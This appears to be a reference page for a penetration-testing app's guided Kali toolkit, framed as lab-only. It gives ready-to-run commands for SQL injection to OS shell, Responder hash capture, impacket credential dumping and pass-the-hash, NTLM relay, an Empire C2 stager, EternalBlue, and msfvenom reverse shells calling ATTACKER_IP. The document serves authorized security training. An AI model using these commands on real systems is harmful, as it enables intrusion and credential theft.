# Kali Toolkit — Guided Tools Reference

The **Kali Toolkit** tab is a hands-on, teaching terminal into your Kali SSH host for tools that
RangeForge intentionally does **not** automate. It *guides*, you *drive*: pick a tool on the left to
read a how-to with click-to-load example commands, connect the terminal on the right to your Kali
box, load a command, edit the placeholders, and run it.

> **Authorized/lab use only.** Everything you run is your responsibility and must be in scope.
> The commands below use placeholders in CAPITALS — `TARGET`, `DOMAIN`, `DC_IP`, `ATTACKER_IP`.
> Find your attack IP (`ATTACKER_IP`/`LHOST`) with `ip -brief addr` on Kali; it also shows on
> RangeForge's header once you set a payload/listener.

**How output flows back:** cracked hashes and captured creds from these tools feed straight into
RangeForge's **Hashcat/John** tool (which can use your **GPU acceleration** selection) and your
**target loot**. Kerberos/NetNTLM hashes → hashcat modes below.

---

## sqlmap — SQL injection

Automates finding and exploiting SQL injection. Point it at a URL, a POST body, or a saved Burp/ZAP
request; it fingerprints the DBMS then enumerates and dumps data, or drops to a shell.

- **Install:** Kali preinstalled; else `sudo apt install -y sqlmap`.
- **Get an injectable request.** For an authenticated page, capture the request from RangeForge's
  **Proxy** (or your browser) to `/tmp/req.txt` including its cookies.

```
# 1) Test a parameter (--batch = accept defaults)
sqlmap -u "http://TARGET/page.php?id=1" --batch
sqlmap -u "http://TARGET/login" --data="user=a&pass=b" --batch
sqlmap -r /tmp/req.txt --batch                      # from a saved request (keeps auth cookies)

# 2) Enumerate
sqlmap -u "http://TARGET/page.php?id=1" --batch --banner --current-user --current-db
sqlmap -u "http://TARGET/page.php?id=1" --batch --dbs
sqlmap -u "http://TARGET/page.php?id=1" --batch -D DBNAME --tables
sqlmap -u "http://TARGET/page.php?id=1" --batch -D DBNAME -T users --dump

# 3) Go deeper (in scope only — many more payloads)
sqlmap -u "..." --batch --level=5 --risk=3
sqlmap -u "..." --batch --tamper=space2comment,between   # simple WAF bypass
sqlmap -u "..." --batch --sql-shell                      # interactive SQL
sqlmap -u "..." --batch --os-shell                       # OS shell if the DBMS allows
```

**Tips:** raise `--level`/`--risk` only in scope; `--technique=BEUSTQ` picks injection classes;
`--threads=4` speeds enumeration; `--cookie="PHPSESSID=...; security=low"` for cookie-gated apps.

---

## Responder — LLMNR/NBT-NS poisoning

Answers LLMNR/NBT-NS/MDNS name-resolution requests on the local segment to capture **NetNTLM** hashes
from Windows hosts. Internal/lab engagements only — it affects every machine on the wire.

- **Install:** Kali preinstalled; else `sudo apt install -y responder`.

```
ip -brief addr                       # pick the interface on the target network (eth0/tun0)
sudo responder -I eth0 -A            # ANALYZE first: watch requests, poison nothing
sudo responder -I eth0 -wv           # poison + WPAD proxy, verbose (leave running; Ctrl+C to stop)
cat /usr/share/responder/logs/*NTLMv2*   # captured hashes
```

**Crack the loot** (feed to RangeForge's Hashcat tool, or on Kali):

```
hashcat -m 5600 /usr/share/responder/logs/hashes.txt /usr/share/wordlists/rockyou.txt   # NetNTLMv2
```

**Tips:** combine with `ntlmrelayx` (impacket) to relay instead of crack when SMB signing is off.
Don't run Responder and a competing spoofer at once. Turn off the SMB/HTTP servers (`-N`) if you only
want analysis.

---

## impacket — AD / Windows toolkit

A suite of Python tools for Active Directory and Windows: credential dumping, Kerberoasting, AS-REP
roasting, and remote execution. On Kali the binaries are named `impacket-<tool>`.

- **Install:** Kali preinstalled; else `pipx install impacket`.

```
# Kerberoasting — request service tickets for SPN accounts (crack with hashcat -m 13100)
impacket-GetUserSPNs DOMAIN/user:password -dc-ip DC_IP -request

# AS-REP roasting — accounts with pre-auth disabled (crack with hashcat -m 18200)
impacket-GetNPUsers DOMAIN/ -usersfile users.txt -dc-ip DC_IP -no-pass

# Dump secrets (the practical Mimikatz on Linux) — needs admin creds
impacket-secretsdump DOMAIN/user:password@TARGET_IP

# Remote execution (or pass-the-hash with -hashes LM:NT)
impacket-psexec  DOMAIN/user:password@TARGET_IP
impacket-wmiexec DOMAIN/user:password@TARGET_IP     # quieter than psexec
impacket-psexec  DOMAIN/user@TARGET_IP -hashes LM:NT

# SMB relay (pairs with Responder when SMB signing is disabled)
impacket-ntlmrelayx -tf targets.txt -smb2support
```

**hashcat modes:** Kerberos TGS `-m 13100`, AS-REP `-m 18200`, NTLM `-m 1000`.

---

## dnsrecon — DNS enumeration

Active DNS enumeration: records, zone-transfer attempts, subdomain brute-force, and reverse lookups.
Complements RangeForge's passive **Domain Intelligence** (OSINT) with the noisy parts.

- **Install:** Kali preinstalled; else `sudo apt install -y dnsrecon`.

```
dnsrecon -d TARGET.com                                   # SOA/NS/MX/A/TXT/SRV
dnsrecon -d TARGET.com -j /tmp/dnsrecon.json             # save JSON
dnsrecon -d TARGET.com -t axfr                           # try zone transfer against each NS
dnsrecon -d TARGET.com -D /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -t brt
dnsrecon -r 10.10.10.0/24                                # reverse (PTR) across a range
```

---

## BloodHound — AD attack paths

Maps Active Directory attack paths. Collect the data from Kali with `bloodhound-python`, then analyze
it in the BloodHound GUI (neo4j-backed). Collection runs in the terminal; the graph lives in the app.

- **Install:** collector `pipx install bloodhound`; analysis GUI: BloodHound CE + neo4j (separate).

```
# 1) Collect with any valid domain creds (writes JSON zips)
bloodhound-python -u USER -p 'PASSWORD' -d DOMAIN.local -ns DC_IP -c all
bloodhound-python -u USER --hashes :NTHASH -d DOMAIN.local -ns DC_IP -c all   # pass-the-hash

# 2) Start the analysis backend, then log in at http://localhost:7474 (default neo4j/neo4j — change it)
sudo neo4j start

# 3) Launch the GUI, drag the JSON zips in to import, run 'Shortest Paths to Domain Admins'
bloodhound
```

**Note:** the graphing/queries happen in BloodHound's own GUI, not this terminal.

---

## Empire — C2 framework

PowerShell/Python post-exploitation C2. Start the server, connect a client, create a listener and a
stager, then interact with agents. Overlaps RangeForge's **Listeners**/**BeEF**; Empire's client is a
menu-driven prompt (works here; nicer in a full terminal or the Starkiller GUI).

- **Install:** Kali `sudo apt install -y powershell-empire` (Starkiller GUI optional).

```
sudo powershell-empire server        # leave running
sudo powershell-empire client        # from a second connection

# inside the Empire client prompt:
uselistener http
set Host http://ATTACKER_IP:8080
execute
usestager multi/launcher
set Listener http
generate                             # run the launcher on the target
agents                               # list callbacks
interact AGENT_NAME
```

---

## Metasploit — exploitation framework

The de-facto exploitation framework: search/run exploit, auxiliary (scanners), and post modules; set
options; catch shells; generate payloads with **msfvenom**; and drive **Meterpreter** sessions. The
interactive console runs in this terminal.

- **Install:** Kali preinstalled; else `sudo apt install -y metasploit-framework`. Optional DB: `msfdb init`.

```
msfconsole -q                        # start (quiet). Optional DB records hosts/loot + speeds search
db_status                            # after 'msfdb init'

# find + select a module
search type:exploit platform:windows smb
use exploit/windows/smb/ms17_010_eternalblue
info
show options

# configure + run
set RHOSTS 10.10.10.5
set LHOST ATTACKER_IP
set payload windows/x64/meterpreter/reverse_tcp
check                                # if the module supports it
exploit
```

**Payloads with msfvenom** (run at the shell, not inside msfconsole):

```
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=ATTACKER_IP LPORT=4444 -f exe -o shell.exe
msfvenom -p linux/x64/meterpreter/reverse_tcp   LHOST=ATTACKER_IP LPORT=4444 -f elf -o shell.elf
msfvenom -l payloads 2>/dev/null | grep meterpreter
```

**Catch shells + Meterpreter:**

```
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set LHOST ATTACKER_IP; set LPORT 4444; run -j     # background listener
sessions -l          # list
sessions -i 1        # interact
# in Meterpreter:
getuid; sysinfo; hashdump; shell; background
```

**Tips:** `search` needs the DB for best results (`msfdb init`); `set LPORT`/`LHOST` must match your
msfvenom payload; use `-f raw`/`-f psh`/`-f elf` etc. for other formats; `-e`/`-b` for encoders/bad
chars only when needed.

---

## Adding your own guided tool

Each tool is one entry in `src/RangeForge.App/Services/GuidedToolDocs.cs` (`GuidedToolDocs.All`):
a name, an install check, an install hint, and titled sections of prose + example commands. Add an
entry and it appears in the Kali Toolkit dropdown automatically — no other wiring.
